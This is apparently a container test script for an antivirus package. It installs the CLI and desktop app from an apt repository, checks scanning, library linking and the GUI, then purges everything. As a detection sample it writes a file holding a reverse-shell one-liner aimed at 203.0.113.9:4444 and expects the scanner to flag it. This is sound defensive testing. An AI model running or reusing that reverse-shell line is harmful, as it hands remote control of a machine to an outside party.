#!/bin/bash
# Installs antiVirs from an apt repository the way the README says, runs both programs as an ordinary user, and removes
# them again. As root; it changes the system, so only in a container.
# usage: test-package.sh <antivirs.sources: file or https address> <expected version>
set -euo pipefail
source="$1"; version="$2"; export DEBIAN_FRONTEND=noninteractive
step() { echo "--- $*"; }
quiet() { "$@" > /tmp/apt.log 2>&1 || { tail -40 /tmp/apt.log; exit 1; }; }
installed() { dpkg-query -W -f '${Status}' "$1" 2>/dev/null | grep -q '^install ok'; }

step "add the repository"
quiet apt-get update
list=/etc/apt/sources.list.d/antivirs.sources
case "$source" in
    https:*) quiet apt-get install -y --no-install-recommends curl ca-certificates; curl -fsSLo $list "$source" ;;
    *) cp "$source" $list ;;
esac
apt-get update > /tmp/apt.log 2>&1 || { cat /tmp/apt.log; exit 1; }
if grep -E '^(W|E):' /tmp/apt.log; then exit 1; fi        # an unsigned or badly signed repository is only a warning in places

step "command line"
desktop_before=no; if installed libx11-6; then desktop_before=yes; fi
quiet apt-get install -y --no-install-recommends antivirs-cli
[ "$(dpkg-query -W -f '${Version}' antivirs-cli)" = "$version" ]
if [ $desktop_before = no ] && installed libx11-6; then echo "the command line brought desktop libraries"; exit 1; fi
useradd -m tester
as() { runuser -u tester -- env HOME=/home/tester LANG=C.UTF-8 "$@"; }
libraries() { local missing; missing="$(find /usr/lib/antivirs -name '*.so' ! -name 'libcoreclrtraceptprovider.so' -exec ldd {} + 2>/dev/null | grep 'not found' || true)"; [ -z "$missing" ] || { echo "$missing"; exit 1; }; }
libraries
help="$(as antivirs-cli)"; [[ "$help" == *'antivirs-cli scan'* ]]
mkdir /home/tester/Downloads
printf '#!/bin/bash\nbash -i >& /dev/tcp/203.0.113.9/4444 0>&1\n' > /home/tester/Downloads/update.sh
chown -R tester: /home/tester/Downloads
code=0; as antivirs-cli scan /home/tester/Downloads || code=$?; [ $code -eq 2 ]

step "desktop"
quiet apt-get install -y --no-install-recommends antivirs xvfb x11-utils procps desktop-file-utils
dpkg -V antivirs antivirs-cli; libraries
code=0; as antivirs-cli scan /usr/lib/antivirs /usr/bin || code=$?; [ $code -eq 0 ]
desktop-file-validate /usr/share/applications/antivirs.desktop
Xvfb :7 -screen 0 1280x860x24 -nolisten tcp > /dev/null 2>&1 & sleep 2
as env DISPLAY=:7 antivirs > /tmp/gui.log 2>&1 &
for _ in $(seq 30); do sleep 1; DISPLAY=:7 xwininfo -root -tree 2>/dev/null | grep '"antiVirs"' > /dev/null && shown=1 && break; done
sleep 3; cat /tmp/gui.log
[ "${shown:-}" = 1 ]
pgrep -u tester -x antivirs > /dev/null
code=0; as env DISPLAY=:7 timeout 10 antivirs || code=$?; [ $code -eq 0 ]    # a second start only shows the first one
if grep unhandled /home/tester/.local/share/antiVirs/app.log; then exit 1; fi
pkill -u tester -x antivirs; sleep 1

step "remove"
quiet apt-get purge -y antivirs
as antivirs-cli status > /dev/null || [ $? -le 2 ]                             # the command line goes on without the desktop app
quiet apt-get purge -y antivirs-cli
rm $list
left="$(find / -xdev -iname '*antivirs*' -not -path '/proc/*' -not -path '/home/*' -not -path '/repo/*' -not -path '/var/cache/*' -not -path '/var/log/*' -not -path '/var/lib/apt/lists/*' 2>/dev/null || true)"
[ -z "$left" ] || { echo "left behind: $left"; exit 1; }
echo "OK"
